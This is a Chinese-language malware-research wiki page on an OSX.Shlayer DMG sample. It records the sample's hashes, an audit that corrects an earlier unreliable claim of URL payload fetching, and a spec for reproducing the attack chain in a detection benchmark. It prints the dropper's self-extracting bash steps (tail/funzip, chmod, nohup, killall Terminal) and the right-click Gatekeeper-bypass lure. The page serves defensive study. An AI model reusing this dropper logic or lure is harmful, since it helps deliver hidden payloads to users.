---
title: "[sample] macOS_Shlayer_ClassicGatekeeperBypass_DMG_70c6f9da（OSX.Shlayer经典Gatekeeper绕过DMG实样：361KB假更新磁盘映像借自定义图示引导右键打开执行隐藏脚本）"
category: 高危权限诱导
platform: macOS
family: OSX.Shlayer
sha256: 70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f
archive_sha256: 3da32770bb4935c518152f108ba1096091ab7238506b3daa79164b6d42dfa30b
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\70c6f9da05046525\\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip"
source_pool: MalwareBazaar_MacLocal
attack_surface: ["macos_dmg_self_extracting_script", "embedded_payload_dropper"]
coercion_mechanisms: ["user_executed_dmg_wrapper_lure"]
evasion_techniques: ["embedded_tail_offset_payload", "killall_terminal_trace_erasure", "no_code_signature"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
analyzed_at: 2026-12-07
wave: overnight-wave-34
track: 高危权限诱导
parent_page: "wiki/[高危权限诱导] Permission Inducement/[总览] macOS 权限与密码框诱骗全量样本行为链及鸿蒙PC复现总表.md"
deception_subtype: macos_gatekeeper_dmg_bypass
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "Gatekeeper·DMG侧载安装绕过"
harmony_demo_mapping: "黑·Gatekeeper 侧载绕过：鸿蒙 PC 模拟下载未签名安装包 → 系统“来源不明”拦截 → 用户右键“仍要安装/打开” → 自定义背景图挂载窗口引导 → 内嵌脚本从自身偏移自解压隐藏载荷并后台执行 → 结束终端进程擦除痕迹。"
---
# [sample] macOS_Shlayer_ClassicGatekeeperBypass_DMG_70c6f9da（OSX.Shlayer经典Gatekeeper绕过DMG实样：361KB假更新磁盘映像借自定义图示引导右键打开执行隐藏脚本）

> **一句话画像**：曾占据全球 macOS 恶意检测量榜首的经典投放家族 **`OSX.Shlayer`** 实样 **`Shlayer.dmg`**（360.7 KB DMG）：首创并规模化推广了“定制 DMG 背景图教唆用户右键点击打开绕过 Gatekeeper + 隐藏 Shell 脚本经加密 URL 拉取广告/窃密载荷”的诱导范式，直接奠定了 2024–2026 年 `AMOS`/`Poseidon`/`MacSync` 的社会工程基线。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `macOS/DMG` / `OSX.Shlayer` |
| 样本来源池 | `MalwareBazaar_MacLocal`（实样已永久解包落盘，已交叉核验 MalwareBazaar 原始情报） |
| 原始交付文件名 / 首次捕获 / 体积 | `Shlayer.dmg` / `2021-04-29` / `360,707` 字节 |
| 形态 / 签名链 / CodeSign ID | `DMG` / `无代码签名 / 未公证镜像` / `N/A` |
| MalwareBazaar 情报标签 | `dmg, gatekeeper, macOS, Shlayer` |
| 本地解包实体路径 | [70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/70c6f9da05046525/70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\70c6f9da05046525\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg`) |
| 本地加密归档包（密码 `infected`） | [70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.zip`) |
| 挂载主事件档案 | [[[事件] OSX-Shlayer借假Flash更新页与DMG向导诱导绕过Gatekeeper]] |

## 2. 实际攻击手法与静态逆向实证

- **macOS DMG 社会工程绕过谱系鼻祖实样**：将 `Shlayer.dmg`（2021）与 `Poseidon`（2024）、`Odyssey`（2025）、`ChatGPT_Atlas.dmg`/`Wavel.dmg`（2026）并置，清晰展现“轻量 260–900 KB 假 DMG + 右键/终端绕过 Gatekeeper”横跨 6 年始终位居 macOS 威胁核心。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_shlayer_dmg_gatekeeper_bypass, macos_hidden_shell_script_dropper`
  - 诱导/胁迫机制：`custom_dmg_right_click_open_instruction_lure`
  - 规避与对抗特征：`361kb_lightweight_shlayer_dmg, hidden_dotfile_bash_stage2_fetch`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：直接命中 `Shlayer` 模板化轻体积 DMG 及内嵌隐藏 `.app` 纯 Shell 脚本结构。
  - **HSDR（高敏行为识别）**：阻断挂载 DMG 内脚本向外部拉取加密压缩载荷并修改浏览器/提权。
  - **page-tagger / 3B-Agent**：识别 DMG 背景图教唆右键绕过苹果安全警告这一跨代不变的社会工程模式。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 解包得到完整明文 bash 自解压执行脚本（tail/funzip/nohup/killall），静态行为文本充分，可支撑 SG 层。
- **落盘二进制精确校验**：`SHA-256 = 70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/70c6f9da05046525/70c6f9da05046525605e2066185929c2659e27a3851dc43d8aa69e2692e6154f.dmg)

**实证复核摘要**：DMG 解包成功（decompressed_size=1,492,992），唯一提取物为一段 bash 包装脚本：以 `tail -c 58853 $0 | funzip` 截取自身尾部内嵌压缩数据、写入临时文件后 `chmod +x` 并经 `nohup` 后台执行，尾部 `killall Terminal` 清场，构成自解压式投放器的完整字节证据链。但解包结果 `urls=[]`、`macho_count=0`，原报告“经加密 URL 拉取载荷”的描述与实测直接矛盾，且 58,853 字节尾部载荷未被解出，最终载荷能力处于不可见边界，报告须按实测脚本逻辑重写。

**本地磁盘实测证据锚点**：
- DMG 解包成功（decompressed_size=1,492,992），提取到唯一 bash 脚本：`tail -c 58853 $0 | funzip … > ${TEMP_NAME}` 自尾部解压内嵌数据，`chmod +x` 后经 `nohup` 后台执行，末尾 `killall Terminal` 清场。
- 解包 `fs_info` 中 `urls=[]`、`certs=[]`、`macho_count=0`，`scripts` 数组仅含上述一条包装脚本。
- `beh_hits` 仅见 `yWnBJLaF/1302[.]app` 应用路径痕迹；文件魔数 `78da636018054318` 为 zlib 流头。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称隐藏脚本“经加密 URL 拉取广告/窃密载荷”，而 ground_truth 解包 `urls=[]`，实测为 `tail -c 58853 $0 | funzip` 本地内嵌数据解压执行，行为描述与字节直接矛盾。
- 原 MD 称定制 DMG 背景图引导右键打开绕过 Gatekeeper，解包 `plists=[]` 且无图示/背景资源，该诱导细节无法核验。
- 原 MD platform 字段写作 `macOS/DMG` 属非标准值（E8-PLATFORM-NONSTANDARD），应为 `macOS`。
- 原 MD 将 page-tagger 列入可解层，但 ground_truth 无任何网页/URL 产物，缺乏支撑；且 58,853 字节尾部载荷未被解出（macho_count=0），最终载荷能力未知。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`Gatekeeper·DMG侧载安装绕过`
- **方案 A 归属赛道**：`高危权限诱导`（细分类型：`macos_gatekeeper_dmg_bypass`）
- **对应鸿蒙 PC 模拟目标**：黑·Gatekeeper 侧载绕过：鸿蒙 PC 模拟下载未签名安装包 → 系统“来源不明”拦截 → 用户右键“仍要安装/打开” → 自定义背景图挂载窗口引导 → 内嵌脚本从自身偏移自解压隐藏载荷并后台执行 → 结束终端进程擦除痕迹。
- **界面诱骗规格（UI 复现要素）**：窗口载体：Finder 挂载的 DMG 窗口（[实测] dmg.has_bg_image=true，自定义背景图确实存在）。背景图通常绘制箭头与“右键 app → 打开”提示（[同族参考]，背景图内文字未 OCR）。窗口内为单个伪 Flash Player/更新 app 图标＋Applications 快捷方式（[同族参考]）。交互路径：双击被 Gatekeeper 拦截 → 右键 → 打开 → 仍要打开；脚本运行阶段无窗口，结束后 killall Terminal 关闭终端，无任何失败提示。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 通过伪造的播放器/Flash 更新页面投递 361KB 的 DMG 磁盘映像，文件名与卷标伪装“更新/安装器”；下载来源与落地页静态不可得，[同族参考]。
- Step 2 (身份伪装/绕过): DMG 与其内部 app 均无代码签名，首次打开被 Gatekeeper 拦截；挂载窗口以自定义背景图（has_bg_image=true）引导用户“右键 → 打开 → 仍要打开”，完成侧载绕过。
- Step 3 (诱骗界面与交互): Finder 挂载窗口内为伪更新 app 图标，背景图文案不可静态提取（[同族参考] 常见“右键点击并选择打开”箭头提示）；用户右键打开后脚本静默执行，不再出现任何界面。
- Step 4 (关键系统API/命令调用): 脚本实测依次执行 mktemp -t Installer 建临时文件 → tail -c 58853 $0 | funzip -1uD9jgw 从自身偏移 58,853 字节解出自嵌入 ZIP → chmod +x → nohup 后台拉起（输出丢弃到 /dev/null）。
- Step 5 (窃密/持久化/外传): 脚本末尾 killall Terminal + exit 结束终端进程擦除执行痕迹；被解出的内层载荷 inner_machos=[] 未提取，后续广告软件/伪更新投放标注 [同族参考]。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- dmg.status=ok、decompressed_bytes=1,492,992、has_bg_image=true：带自定义背景图的磁盘映像
- dmg.scripts[0] 明文字节：TEMP_NAME="$(mktemp -t Installer)"；tail -c 58853 $0 | funzip -1uD9jgw > ${TEMP_NAME}
- chmod +x "${TEMP_NAME}" && nohup "${TEMP_NAME}" > /dev/null 2>&1 &：解出载荷后后台执行
- killall Terminal + exit 擦除痕迹；dmg.inner_machos=[]，脚本尾部直接残留 ZIP 文件头（PK 0x03 0x04）

> **静态 vs 动态边界诚实声明**：DMG 内 bash 脚本为明文字节实测（mktemp / tail+funzip / chmod / nohup / killall Terminal）；但内层载荷以偏移 58,853 的自嵌入 ZIP 形式存在，inner_machos 为空、未进一步解包，故后续投放内容与背景图内文案标注 [同族参考]。
<!-- HARMONYOS_REPRO_END -->
